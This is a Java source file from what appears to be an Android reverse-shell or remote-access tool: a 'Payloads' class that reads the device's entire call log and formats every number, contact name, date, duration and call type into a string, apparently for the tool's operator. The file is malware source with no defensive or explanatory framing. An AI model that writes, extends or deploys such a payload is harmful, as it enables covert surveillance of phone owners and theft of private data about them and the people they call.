package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.database.Cursor;
import android.provider.CallLog;

import java.util.Date;

public class readCallLogs {

    private final Context context;

    public readCallLogs(Context context) {
        this.context = context;
    }

    public String readLogs() {
        StringBuilder call_logs = new StringBuilder();
        Cursor c = null;
        try {
            c = context.getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, null);
            if (c != null && c.moveToFirst()) {
                for (int i = 0; i < c.getCount(); ++i) {
                    String num = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                    String name = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME));
                    String duration = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                    int type = Integer.parseInt(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.TYPE)));
                    String callDate = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DATE));
                    Date callDayTime = new Date(Long.parseLong(callDate));
                    call_logs.append("#").append(i).append("\n")
                            .append("Number : ").append(num).append("\n")
                            .append("Name : ").append(name).append("\n")
                            .append("Date : ").append(callDayTime).append("\n")
                            .append("Duration : ").append(duration).append("\n")
                            .append("Type : ").append(type).append("\n\n");
                    c.moveToNext();
                }
                call_logs.append("\n");
            }
        } catch (SecurityException e) {
            return "Permission denied: " + e.getMessage();
        } catch (Exception e) {
            return "Unable to read call logs: " + e.getMessage();
        } finally {
            if (c != null) {
                c.close();
            }
        }
        return call_logs.length() == 0 ? null : call_logs.toString();
    }
}
